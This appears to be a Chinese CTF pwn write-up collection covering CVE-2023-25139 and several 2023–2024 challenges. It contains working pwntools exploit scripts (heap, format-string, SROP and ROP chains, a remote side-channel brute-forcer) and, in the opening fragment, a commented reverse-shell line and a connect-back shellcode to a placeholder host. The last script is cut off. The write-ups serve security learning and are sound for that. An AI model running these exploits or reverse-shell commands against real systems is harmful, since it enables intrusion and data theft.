#debug('b *$rebase(0x357c)\nb *$rebase(0x34f3)\n')
reg('a:b:0', '0', 0x3e8, 0x10, 3)
reg('c:c:0', '0', 0x3e8, 0x400, 3)

environ = libc_base + libc.sym['environ']
stdout = libc_base + libc.sym['_IO_2_1_stdout_']
system, binsh = get_sb()
_IO_wfile_jumps = libc_base + 0x1f3240

#debug('b *$rebase(0x357c)')

pl = p64(0)*2 + b'a:b:0'.ljust(0x20, b'\x00') + p64(environ) #+ p64(0x400)
edit(b'c', b'c', len(pl), pl, 3)

#debug('b *$rebase(0x1a32)')

show('a', 'b', 2)

stack = l64()

#debug('b *$rebase(0x357c)')
pl = b'\x00'*0x80 + b'a:b:0'.ljust(0x20, b'\x00') + p64(stack - 0xca0) + p64(0x400)
edit(b'c', b'c', len(pl), pl, 3)

#debug('b *$rebase(0x357c)\nb *$rebase(0x34f3)\n')

rdi = libc_base + 0x240e5
rsi = libc_base + 0x2573e
rdx = libc_base + 0x26302
rax = libc_base + 0x40123
ret = libc_base + 0x23159
mprotect = libc_base + libc.sym['mprotect']

#pl = p64(ret) + p64(rdi) + p64(stack - 0xca0 + 0x20) + p64(system)
#pl += b'/bin/sh'
#pl += b'/bin/sh -i >& /dev/tcp/x/x 0>&1\x00'

#debug('b *$rebase(0x357c)')
pl = p64(rdi) + p64((stack >> 16) << 16) + p64(rsi) + p64(0x10000) + p64(rdx) + p64(0x7)
pl += p64(mprotect) + p64(stack - 0xca0 + 0x40)
pl += asm(shellcraft.connect('xx.xx.xx.xx.xx', xx) + shellcraft.open('/flag') + shellcraft.read(2, stack + 0x1000, 0x100) + shellcraft.write(1, stack + 0x1000, 0x100))

edit(b'a', b'b', len(pl), pl, 3)

lg('stack', stack)
lg('stdout', stdout)
lg('libc_base', libc_base)
#debug()
inter()
```

## CVE-2023-25139

原文链接:

[30068 – (CVE-2023-25139) incorrect printf output for integers with thousands separator and width field (CVE-2023-25139) (sourceware.org)](https://sourceware.org/bugzilla/show_bug.cgi?id=30068)

这个cve原理很简单

在glibc2.37的某些版本,例如Ubuntu GLIBC 2.37-0ubuntu1(Ubuntu GLIBC 2.37-0ubuntu2就修复了)

当调用[setlocale函数](`setlocale` 函数安装指定的系统本地环境或其一部分，作为新的 C 本地环境。修改保持效果，并影响所有关乎本地环境的 C 库函数执行，到下次调用 `setlocale` 为止。若 `locale` 为空指针，则 `setlocale` 查询当前 C 本地环境而不修改它。)

如果设置LC_NUMERIC或LC_ALL为一个含有千位分割符的地区

```c
#define __LC_CTYPE		 0
#define __LC_NUMERIC		 1
#define __LC_TIME		 2
#define __LC_COLLATE		 3
#define __LC_MONETARY		 4
#define __LC_MESSAGES		 5
#define __LC_ALL		 6
#define __LC_PAPER		 7
#define __LC_NAME		 8
#define __LC_ADDRESS		 9
#define __LC_TELEPHONE		10
#define __LC_MEASUREMENT	11
#define __LC_IDENTIFICATION	12
```

例如”en_US.UTF-8”

然后在使用格式化字符串时,如果有**“%-‘nd”**,即使用数字分隔符左对齐n个字符位格式化一个整型

那么整型有几个千位分隔符,格式化的结果就会多出几位

例如

```c
#include <stdio.h>
#include <locale.h>
#include <string.h>

int main (void)
{
  char buf[strlen ("1234567890123:") + 1];
  __builtin_memset (buf, 'x', sizeof (buf));
  if (setlocale (6, "en_US.UTF-8"))
    {
      printf ("1234567890123:\n");
      printf ("%-'13ld:\n", 1234567999L);
      sprintf (buf, "%0+ -'13ld:", 1234567L);
      for (size_t i = 0; i < strlen ("1234567890123:") + 1; i++)
	{
	  printf ("%c", buf[i]);
	}
      printf ("\n");
    }
  return 0;
}
```

output,两个千位分隔符所以多出两个字符位

```
1234567890123:
+1,234,567     :
+1,234,567
```

因此如果sprintf使用这个格式化字符串,就有可能会造成缓冲区溢出

特别是缓冲区大小刚好的时候,因为sprintf会在拼接的格式化字符串后面置’\0’

## rand

当随机数函数的种子是由rand(time(0))生成的

time(0)精确到秒,是可以被预测

所以只要在本地同一时间运行一个相同的获得随机数代码

那么我们就可以预测到生成的随机数

# 2023tctf-c00ledit

**标签:stdout泄露libc|有符号溢出|ROP**

**题目介绍:**Try the “edit” feature.

程序只提供了两个功能

**add**

```c
int __fastcall sub_1354(__int64 a1, __int64 a2, __int64 a3, int a4)
{
  int v4; // r12d
  _QWORD *v6; // rbx

  v4 = num_dword_40E4;
  if ( (unsigned int)num_dword_40E4 > 0xF )
    return puts("Enough!");
  v6 = malloc(0x10uLL);
  ptr_qword_4060[v4] = v6;
  *v6 = 4096LL;
  v6[1] = malloc(0x1000uLL);
  __printf_chk(1LL, "Current node: %d\n", (unsigned int)v4);
  ++num_dword_40E4;
  return a4;
}
```

每一次add item,会分配一个0x10chunk,用于记载大小和指针

**edit**

```c
int edit()
{
  const char *v0; // rdi
  __int64 idx; // rbp
  __int64 offset; // rbx
  int result; // eax

  v0 = "No chance!";
  if ( edittime_dword_40E0 > 16 )
    return puts(v0);
  __printf_chk(1LL, "Index: ");
  v0 = "Invalid index!";
  idx = readnum();
  if ( !ptr_qword_4060[idx] )
    return puts(v0);
  __printf_chk(1LL, "Offset: ");
  offset = readnum();
  if ( offset + 7 >= *(_QWORD *)ptr_qword_4060[idx] )
  {
    v0 = "Invalid offset!";
    return puts(v0);
  }
  __printf_chk(1LL, "Content: ");
  result = read(0, (void *)(*(_QWORD *)(ptr_qword_4060[idx] + 8LL) + offset), 8uLL);// vuln
  ++edittime_dword_40E0;
  return result;
}
```

edit时,能够自己指定edit的item和修改的偏移起始

程序没有输出item内容的功能

存在的漏洞点是,edit读入的下标索引的类型是有符号数,转化数字使用的是atol,也就是说没有对负数进行检测

因此如果item下标索引输入负数,就能够通过bss段上的stdout等指针修改对应的FILE结构体

又因为程序存在进入io链的输出函数,所以我们自然能够想到利用stdout泄露libc

通过IO_FILE的知识可以知道,当满足一些条件时能够输出__IO_write_base至__IO_write_ptr之间的内容

因此可以修改__IO_write_ptr指针

不过我们需要先对stdout的flag进行一些修改

它的flag&_IO_CURRENTLY_PUTTING标志位应该为1,IO_NO_WRITES为0,其他另行判断

确保IO_OVERFLOW不会修改我们写入的IO_write_ptr

以此泄露出libc

再之后,官方题解是利用_IO_obstack_jumps这个vtable表

还有一些选手是利用修改libc.so的got.plt

不过我选择的是再次利用stdout泄露environ,打rop

**exp:**

```py
from pwn import*

elf_path='./chall'

libc=ELF('./libc.so.6')

elf=ELF(elf_path)
context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(cintent)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
    if(script):
        gdb.attach(p, script)
    else:
        gdb.attach(p)
        pause()

def add():
	sla(b'Your choice: ',b'1')

def edit(idx,offset,content):
	sla(b'Your choice: ',b'3')
	sla(b'Index: ',tbs(idx))
	sla(b'Offset: ',tbs(offset))
	sa(b'Content: ',content)

p=process(elf_path)
#p=remote('111.231.174.57',10101)
edit(-8,-131,p32(0xfbad0800))

edit(-8,-91,b'\x20')
p.recv(5)
libc.address=u64(p.recv(6).ljust(8,b'\x00'))-0x12f0-2205568
leak('libc',libc.address)

edit(-8,-91,p64(libc.sym['__environ']+8))
for i in range(6):
	p.recv()

#p.recv(0x9f0+13)
p.recv(0xa03)

stack=u64(p.recv(6).ljust(8,b'\x00'))
leak('stack',stack)

add()
edit(0,-24,p64(stack-0x130))
#dbg()
edit(0,8,p64(next(libc.search(b'/bin/sh'))))
edit(0,24,p64(libc.sym['system']))
edit(0,16,p64(libc.address+0x2a3e6))
edit(0,0,p64(libc.address+0x2a3e5))
irt()
```

遇到使用索引却没有检测正负的都要当心

# 2023tctf-无中生有

**标签:elf|vdso|可执行栈**

**题目介绍:**

题目的意思很明确,让选手自己构建一个ELF上传到靶机运行

不过对ELF有不少要求

1. 大小有限制
2. 必须是静态链接
3. 不能有syscall和int 80h
4. 每个段不能同时有写和执行的权限

此外,启动ELF时还有继承的沙盒

```c
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x0c 0xc000003e  if (A != ARCH_X86_64) goto 0014
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x15 0x11 0x00 0x00000000  if (A == read) goto 0021
 0004: 0x15 0x10 0x00 0x0000000c  if (A == brk) goto 0021
 0005: 0x15 0x0f 0x00 0x000000e7  if (A == exit_group) goto 0021
 0006: 0x15 0x0e 0x00 0x40000001  if (A == x32_write) goto 0021
 0007: 0x15 0x0d 0x00 0x40000009  if (A == x32_mmap) goto 0021
 0008: 0x15 0x0c 0x00 0x4000000b  if (A == x32_munmap) goto 0021
 0009: 0x15 0x00 0x0c 0x0000003b  if (A != execve) goto 0022
 0010: 0x20 0x00 0x00 0x00000014  A = filename >> 32 # execve(filename, argv, envp)
 0011: 0x15 0x00 0x0a 0x00007fff  if (A != 0x7fff) goto 0022
 0012: 0x20 0x00 0x00 0x00000010  A = filename # execve(filename, argv, envp)
 0013: 0x15 0x07 0x08 0xffffe29e  if (A == 0xffffe29e) goto 0021 else goto 0022
 0014: 0x15 0x00 0x07 0x40000003  if (A != ARCH_I386) goto 0022
 0015: 0x20 0x00 0x00 0x00000000  A = sys_number
 0016: 0x15 0x04 0x00 0x00000001  if (A == write) goto 0021
 0017: 0x15 0x03 0x00 0x00000006  if (A == lstat) goto 0021
 0018: 0x15 0x00 0x03 0x00000005  if (A != fstat) goto 0022
 0019: 0x20 0x00 0x00 0x00000018  A = statbuf # fstat(fd, statbuf)
 0020: 0x15 0x00 0x01 0x00000000  if (A != 0x0) goto 0022
 0021: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0022: 0x06 0x00 0x00 0x00000000  return KILL
```

这些要求其实挺苛刻的,大多数想法因该是让一个段可写可执行,自修改code,变幻出syscall

不过禁止一个段同时拥有写和执行的权限便断了这条路

也有人提到利用elf映射机制将两块物理不相邻的段映射到一起,不过貌似比较难实现

## 解1:

解1的思路,是利用栈必然是要可读可写的

因此,在内核加载elf的判断中只判断了stack段是否有执行权限,而不关注读和写权限

load_elf_binary的源代码如下

```c
/* Stack area protections */
#define EXSTACK_DEFAULT   0     /* Whatever the arch defaults to */
#define EXSTACK_DISABLE_X 1     /* Disable executable stacks */
#define EXSTACK_ENABLE_X  2     /* Enable executable stacks */

int executable_stack = EXSTACK_DEFAULT;
......
for (i = 0; i < loc->elf_ex.e_phnum; i++, elf_ppnt++)
    switch (elf_ppnt->p_type) {
    case PT_GNU_STACK:
        if (elf_ppnt->p_flags & PF_X)
            executable_stack = EXSTACK_ENABLE_X;
        else
            executable_stack = EXSTACK_DISABLE_X;
        break;
......
```

即就算将stack段的权限设置为—x,那么实际运行时权限也是rwx

以此就饶过了不能同时又写和执行权限这个检查

**ELF十六进制:**

```
7F454C4602010100000000000000000002003E0001000000B00040000000000040000000000000001001000000000000000000004000380002004000030002000100000005000000000000000000000000004000000000000000400000000000F500000000000000F500000000000000000020000000000051E574640100000000000000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000048C7C0A2DBC3004835ADDE0000504989E04831F64831D25248C7C0666C6167504889E74831C0B00241FFD04889C74889E6B230B00041FFD04831FFBF01000000B00141FFD00000002E7368737472746162002E74657874000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000B000000010000000600000000000000B000400000000000B0000000000000004700000000000000000000000000000010000000000000000000000000000000010000000300000000000000000000000000000000000000F7000000000000004700000000000000000000000000000001000000000000000000000000000000
```

## 解2:

解2的思路是利用程序启动时存在的vdso段

在vdso段中存在天然的syscall ret gadget

不过如何确定vdso的地址,

方法1是vdso的随机化范围很小,可以尝试爆破

方法2是在栈上能够找到指向vdso的指针,确定偏移就是

## seccomp-tools检测带参数elf

在用seccomp-tools的过程中需要注意的是如果程序需要参数的话，可能就会分析失败。

例如本题

此时最佳办法是在prctl函数设置断点，然后dump第三个指针参数对应的内存。

之后再用disasm功能

```
seccomp-tools disasm dumpfile
```

# 2023强网杯-ez_fmt

**标签:格式化字符串**

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char buf[88]; // [rsp+0h] [rbp-60h] BYREF
  unsigned __int64 v5; // [rsp+58h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stdin, 0LL, 2, 0LL);
  printf("There is a gift for you %p\n", buf);
  read(0, buf, 0x30uLL);
  if ( w == 0xFFFF )
  {
    printf(buf);
    w = 0;
  }
  return 0;
}
```

格式化字符串漏洞,给了libc,会给栈地址

为了不让`w = 0`执行,选择修改printf的返回地址

返回到read处,因为单次长度有限,所以多次利用格式化字符串漏洞,

以此泄露libc并修改main的返回地址为one_gadget

**exp:**

```py
from pwn import*

elf_path='./ez_fmt'

libc=ELF('./libc-2.31.so')

elf=ELF(elf_path)
context.binary=elf_path

#context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
    if(script):
        gdb.attach(p, script)
    else:
        gdb.attach(p)
        pause()

p=process(elf_path)
#p=remote('47.104.24.40',1337)
#gdb.attach(p)
stack=int(ru(b'\n',drop=True)[-12:],16)

leak('stack',stack)

payload=b'%176c%10$hhn%16224c%11$hn%19$paa'
payload+=p64(stack-8)+p64(stack-7)

#dbg()
s(payload)
ru(b'0x')
libc.address=int(r(12),16)-libc.sym['__libc_start_main']-243
stack2=int(ru(b'\n',drop=True)[-12:],16)

leak('stack2',stack2)
leak('libc',libc.address)
leak('startmain',libc.sym['__libc_start_main']+243)

one=libc.address+0xe3b01
leak('one',one)
one=p64(one)
#irt()
payload='%{}c%9$hhn%{}c%10$hn'.format(one[2],one[1]*0x100+one[0]-one[2]).ljust(24,'a').encode()
payload+=p64(stack2+0x68+2)+p64(stack2+0x68)
#dbg()
s(payload)

irt()
```

# 2023强网杯-warmup23

**标签:off-by-null|tcache attack**

保护机制全部开启,存在沙盒,libc是2.35版本

静态分析可以看出是常规的菜单题

但是并没有edit

看主要的add函数

```c
unsigned __int64 add()
{
  int i; // [rsp+Ch] [rbp-14h]
  int v2; // [rsp+10h] [rbp-10h]
  unsigned __int64 v3; // [rsp+18h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  for ( i = 0; i <= 18 && *((_QWORD *)&unk_4040 + i); ++i )
    ;
  if ( i == 19 )
  {
    puts("FUll!");
  }
  else
  {
    printf("Size: ");
    v2 = getnum();
    if ( v2 <= 0 || v2 > 0xFFFF )
    {
      puts("Error!");
    }
    else
    {
      *((_QWORD *)&unk_4040 + i) = malloc(v2);
      if ( !*((_QWORD *)&unk_4040 + i) )
      {
        puts("Error!");
        _exit(0);
      }
      printf("Note: ");
      *(_BYTE *)(*((_QWORD *)&unk_4040 + i) + (int)read(0, *((void **)&unk_4040 + i), v2)) = 0;// off-by-null
      puts("Success~");
    }
  }
  return v3 - __readfsqword(0x28u);
}
```

malloc后即往其中输入数据,存在off-by-null,但也正是这个off-by-null使得无法有效的泄露

因此需要用到2.29及以上的off-by-null手法

见[glibc2.29+的off by null利用 - 跳跳糖](https://tttang.com/archive/1614/)

核心思想是利用部分写修改残余链信息以满足unlink条件,最终目标依然是搞出chunk overlap

并通过大chunk切割后remainer部分放入unsortedbin制造fd,bk泄露libc,heap则可以通过**unlink后更新的bk指针**泄露,当然也可以释放掉刚才申请的chunk,并再往unsortedbin中释放一个chunk再次切割,使得产生的fd,bk包含heap从而泄露,不过这样更麻烦

overlap之后就可以利用其中的barrier去uaf打tcache attack从而任意写(依然无法任意读.不过用任意写stdout可以做到)

再之后做法就多样了可以

1. 任意写stdout,构造io利用链,使用puts等io函数触发io利用链
2. stdout泄露environ,打rop

个人选择方案1,利用obstack链进行攻击,布置好结构后,首先用

`#mov rdx, qword ptr [rdi + 8]; mov qword ptr [rsp], rax; call qword ptr [rdx + 0x20];`gadget完成rdi与rdx的互相交换

之后去执行setcontext+61完成mprotect返回到shellcode处执行orw

```py
from pwn import *
#context.log_level = 'debug'
context.arch = 'amd64'

def add(size,content=b"A"):
    p.sendlineafter(b">> ",b"1")
    p.sendlineafter(b"Size: ",str(size))
    p.sendafter(b"Note: ",content)

def show(idx):
    p.sendlineafter(b">> ",b"2")
    p.sendlineafter(b"Index: ",str(idx))

def delete(idx):
    p.sendlineafter(b">> ",b"3")
    p.sendlineafter(b"Index: ",str(idx))

libc=ELF('./libc.so.6')
p = process("./warmup")
#p=remote('120.24.69.11',12700)
add(0x418, b"A"*0x100) #0 A = P->fd
add(0x108-0x20) #1 barrier
add(0x438, b"B0"*0x100) #2 B0 helper
add(0x438, b"C0"*0x100) #3 C0 = P , P&0xff = 0
add(0x108,b'4'*0x100) #4 barrier
add(0x488, b"H"*0x100) # H0. helper for write bk->fd. vitcim chunk.
add(0x428, b"D"*0x100) # 6 D = P->bk
add(0x108) # 7 barrier

# step 2 use unsortedbin to set p->fd =A , p->bk=D
delete(0) # A
delete(3) # C0
delete(6) # D
# unsortedbin: D-C0-A   C0->FD=A
delete(2) # merge B0 with C0. preserve p->fd p->bk
add(0x458, b'a' * 0x438 + p64(0x551)[:-2]) #0 put A,D into largebin, split BC. use B1 to set p->size=0x551
# recovery
add(0x418)  #2 C1 from ub
add(0x428)  #3 bk  D  from largebin
add(0x418,b"0"*0x100)  #6 fd    A from largein

# step3 use unsortedbin to set fd->bk
# partial overwrite fd -> bk
delete(6) # A=P->fd
delete(2) # C1
# unsortedbin: C1-A ,   A->BK = C1
add(0x418, b'a' * 8)  # 2 partial overwrite bk    A->bk = p
add(0x418) #6

# step4 use ub to set bk->fd
delete(6) # C1
delete(3) # D=P->bk
# ub-D-C1    D->FD = C1
delete(5) # merge D with H, preserve D->fd
add(0x500-8, b'6'*0x488 + p64(0x431)) #3 H1. bk->fd = p, partial write \x00
add(0x3b0) #5 recovery

# step5 off by null
delete(4)
add(0x108,0x100*b'4' + p64(0x550))#4

delete(3) # merge H1 with C0. trigger overlap C0,4,6
gdb.attach(p)
pause()
add(0x438)#3 put libc to chunk 4
show(4)
p.recvuntil(b"Note: ")
libc.address = u64(p.recvline(False).ljust(8,b'\x00')) - (0x7ffff7facce0-0x7ffff7d93000)
print(hex(libc.address))
system_addr = libc.symbols['system']
delete(3)
add(0x458, 0x438*b'6'+p64(0x111)) # fix size for chunk 4. 6 overlap 4
delete(7) # tcache
delete(4) # tcache

show(2)
p.recvuntil(b"Note: aaaaaaaa")
heap = u64(p.recvline(False).ljust(8,b'\x00')) - (0x5555555605e0- 0x55555555f000)
print(hex(heap))

gadget=0x167230
#mov rdx, qword ptr [rdi + 8]; mov qword ptr [rsp], rax; call qword ptr [rdx + 0x20];
#target=0x1234 #要写入的地址
delete(3)
add(0x458,0x438*b'6'+p64(0x111)+p64(((heap>>12)+1)^(libc.sym['_IO_2_1_stdout_']+0xc0)))#3 fd需要用heap处理
delete(2)
aim=heap+0x2c0
setcontext=libc.sym['setcontext']+61
mprotect=libc.sym['mprotect']
shellcode = ''
shellcode += shellcraft.open('./flag')
shellcode += shellcraft.read(3,aim,0x100)
shellcode += shellcraft.write(1,aim,0x100)
payload3 = asm(shellcode)
payload1=flat(
    {	0xa8:mprotect,
    	0x68:heap,
    	0x70:0x1000,
    	0x88:7,
    	0x8:aim,
        0x78:heap+0x1000,
        0x20:setcontext,
        0xa0:aim+0x148,
        0x108:1,
        0x110:0,
        0x138:aim,
        0x128:libc.address+gadget,
        0x118:1,
        0x120:0,
        0x140:1,
    },
    filler = '\x00'
)
add(0x418,payload1+p64(aim+0x150)+payload3)
add(0x100,b'111')
gdb.attach(p,'''
source ./libcdbg/loadsym.py
loadsym /home/aichch/glibc-all-in-one/libs/2.35-0ubuntu3_amd64/.debug/.build-id/89/c3cb85f9e55046776471fed05ec441581d1969.debug
b puts
b printf
'''
)
pause()
add(0x100,p32(0xffffffff)+b'\x00'*20+p64(libc.address+0x2163c0)+p64(aim+0xf0)[:6])

p.interactive()
```

## flat的使用

flat是pwntools提供的数据平坦化函数,会自动转化小端序,不过要提前指定ARCH,否则默认4字节

**在构造setcontext,fake_io时可以提供便利**

以本题为例

```py
flat(
    {   0xa8:mprotect,
        0x68:heap,
        0x70:0x1000,
        0x88:7,
        0x8:aim,
        0x78:heap+0x1000,
        0x20:setcontext,
        0xa0:aim+0x148,
        0x108:1,
        0x110:0,
        0x138:aim,
        0x128:libc.address+gadget,
        0x118:1,
        0x120:0,
        0x140:1,
    },
    filler = '\x00',
    length=0x148
)
```

模板

```py
flat(
    {
        偏移(可不按顺序):值(自动小端序),
    },
    filler = '\x00'#指定填充数据,不指定的话默认用cyclic生成填充
)
```

要对单个字节操作的话,也是一样的,不过要用b前缀`偏移:b'x'`

# 2023安洵杯-side-channel

**标签:侧信道爆破|shellcode构造**

保护没开pie和canary

```c
__int64 sub_40136E()
{
  char v1[10]; // [rsp+6h] [rbp-2Ah] BYREF
  _QWORD v2[4]; // [rsp+10h] [rbp-20h] BYREF

  v2[0] = 'onk u oD';
  v2[1] = 'i tahw w';
  v2[2] = '\n?DIUS s';
  strcpy(v1, "easyhack\n");
  syscall(1LL, 1LL, v1, 9LL);
  syscall(0LL, 0LL, &unk_404060, 4096LL);
  syscall(1LL, 1LL, v2, 24LL);
  sandbox();
  syscall(0LL, 0LL, v1, 58LL);
  return 0LL;
}
```

一眼栈迁移rop,有沙盒

```c
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x0a 0xc000003e  if (A != ARCH_X86_64) goto 0012
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0005
 0004: 0x15 0x00 0x07 0xffffffff  if (A != 0xffffffff) goto 0012
 0005: 0x15 0x05 0x00 0x00000000  if (A == read) goto 0011
 0006: 0x15 0x04 0x00 0x00000002  if (A == open) goto 0011
 0007: 0x15 0x03 0x00 0x0000000a  if (A == mprotect) goto 0011
 0008: 0x15 0x02 0x00 0x0000000f  if (A == rt_sigreturn) goto 0011
 0009: 0x15 0x01 0x00 0x0000005a  if (A == chmod) goto 0011
 0010: 0x15 0x00 0x01 0x000000e7  if (A != exit_group) goto 0012
 0011: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0012: 0x06 0x00 0x00 0x00000000  return KILL
```

只允许了这几个调用,可以看到没有write结合题目名字,猜测是要侧信道爆破

找了一下发现没有可利用的gadget

那么要控制参数只能靠rt_sigreturn系统调用了

但问题又来了如何触发这个系统调用,一个想法是read读取15个字符,但可以观察到主函数中的所用系统调用在使用完后都会`mov eax,0`

那么显然不行,不过可以在程序中找到另一个syscall

`0x40118A#syscall; nop; pop rbp; ret;`

但还有一个问题,即如何完成read系统调用的布置,之前已经说过程序中并没有这样的gadget可以利用,但我们可以发现在原程序最后ret的时候,rdi,rsi,rdx三个寄存器依然保持着最后一个系统调用read的状态,那么直接syscall触发读取15个字节即可,之后再返回到syscall触发srop

然后执行mprotect修改bss段权限,执行open和read,并增加一段shellcode用于逐个字符爆破

```py
shellcode+='''
mov rax,{}
mov bl,[rax]
cmp bl,{}
jz  0x404000
jmp $-0
'''.format(0x404800+pos,char)
```

如果相等则会直接段错误,但如果不等则会无限循环,等待程序处理

**exp:**

```py
from pwn import*

elf_path='./chall'

libc=ELF('./libc.so.6')

elf=ELF(elf_path)
context.binary=elf_path

#context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = ''):
    if(script):
        gdb.attach(p, script)
    else:
        gdb.attach(p)
        pause()

def pwn(pos,char):
	r()
	shellcode=shellcraft.chmod('file',0o777)
	shellcode+=shellcraft.open('flag')
	shellcode+=shellcraft.read(3,0x404800,64)
	shellcode+='''
	mov rax,{}
	mov bl,[rax]
	cmp bl,{}
	jz  0x404000
	jmp $-0
	'''.format(0x404800+pos,char)

	sigframe = SigreturnFrame()
	sigframe.rax=0xa
	sigframe.rdi=0x404000
	sigframe.rsi=0x1000
	sigframe.rdx=0x7
	sigframe.rip=syscall_ret
	sigframe.rsp=0x404460

	payload=p64(0x404460)+p64(syscall_ret)+p64(0x404460)+p64(syscall_ret)+bytes(sigframe)
	payload=payload.ljust(0x400,b'\x00')
	payload+=p64(0x404460)+p64(0x404470)
	payload+=asm(shellcode,vma=0x400000)#pwntools asm带跳转的代码需要指定基址vma
	s(payload)

	payload=b'a'*0x2a+p64(0x404060)+p64(lr)
	#dbg()
	s(payload)
	sleep(0.01)
	s(b'f'*0xf)
	#pause()
flag=""
string=b"0123456789abcdef}"

lr=0x401446
syscall_ret=0x40118A#syscall; nop; pop rbp; ret;
pos=0
b=0
while True:
	time=0
	for i in string:
		print('pos:{} time:{}'.format(pos,time))
		#p=process(elf_path)
		p=remote('47.108.206.43',26052)
		pwn(pos,i)
		r()
		time+=1
		if chr(i)=='}':
			b=1
			break
		try:
			p.recv(timeout = 1)
			p.close()
		except:
			flag += chr(i)
			print(flag)
			p.close()
			break
	if b==1 :
		break
	pos+=1
print('success:'+flag)

# 23099102-a168-11ee-8c62-00163e0447d0
```

# 2023安洵杯-seccomp

**标签:沙盒|rop**

上一题的弱化版,不过远程打不开flag是什么鬼

**exp:**

```py
from pwn import*

elf_path='./chall'

libc=ELF('./libc.so.6')

elf=ELF(elf_path)
context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = ''):
    if(script):
        gdb.attach(p, script)
    else:
        gdb.attach(p)
        pause()

flag=0x404178
lr=0x40136c
syscall_ret=0x40118A#syscall; nop; pop rbp; ret;
p=process(elf_path)
#p=remote('47.108.206.43',43800)
pop_rax_ret=0x3f587
pop_rdi_ret=0x27c65
pop_rdx_ret=0xfd68d
pop_rsi_ret=0x29419
syscall=0x853b2

def pwn():
	r()

	sigframe = SigreturnFrame()
	sigframe.rax=1
	sigframe.rdi=0x1
	sigframe.rsi=0x403fd8
	sigframe.rdx=0x8
	sigframe.rip=syscall_ret
	sigframe.rsp=0x404460

	payload=p64(0x404460)+p64(syscall_ret)+p64(0x404460)+p64(syscall_ret)+bytes(sigframe)+b'flag\0'+b'\0'*3+b'chall\0'
	payload=payload.ljust(0x400,b'\x00')
	payload+=p64(0x404460)+p64(0x4013D4)
	s(payload)

	payload=b'a'*0x2a+p64(0x404060)+p64(lr)

	#dbg()
	s(payload)
	r()
	sleep(0.2)
	s(b'f'*0xf)
	#pause()
	libc.address=u64(r(6).ljust(8,b'\x00'))-libc.sym['setvbuf']
	leak('libc',libc.address)

	payload=p64(0x404800)+p64(pop_rdi_ret+libc.address)+p64(flag)+p64(pop_rsi_ret+libc.address)+p64(0o777)+p64(pop_rax_ret+libc.address)+p64(0x5a)+p64(syscall+libc.address)
	payload+=p64(pop_rdi_ret+libc.address)+p64(flag)+p64(pop_rsi_ret+libc.address)+p64(4)+p64(pop_rax_ret+libc.address)+p64(2)+p64(syscall+libc.address)
	payload+=p64(pop_rdi_ret+libc.address)+p64(3)+p64(pop_rsi_ret+libc.address)+p64(0x404a00)+p64(pop_rdx_ret+libc.address)+p64(64)+p64(pop_rax_ret+libc.address)+p64(0)+p64(syscall+libc.address)
	payload+=p64(pop_rdi_ret+libc.address)+p64(1)+p64(pop_rsi_ret+libc.address)+p64(0x404a00)+p64(pop_rdx_ret+libc.address)+p64(0x40)+p64(pop_rax_ret+libc.address)+p64(1)+p64(syscall+libc.address)
	s(payload)
	sleep(0.2)
	r()
	s(b'a'*0x2a+p64(0x404060)+p64(lr))

	irt()
pwn()
```

# 2024MAPNA-buggy_paint

**标签:tcache attack|UAF**

菜单堆体,libc是2.35版本,无seccomp

核心漏洞是

select选择一个note时,将该note删除掉,依然能进行edit,show等操作,即可uaf

通过这些可以泄露heap和libc

之后再进行tcache attack,使得tcache中的一条链无限指向其自身

依此申请的管理节点chunk与缓存可写chunk重叠

从而达到任意写任意读

这里选择泄露environ,打rop

**exp:**

```py
from pwn import*

elf_path='./chall'

libc=ELF('./libc.so.6',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

#context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
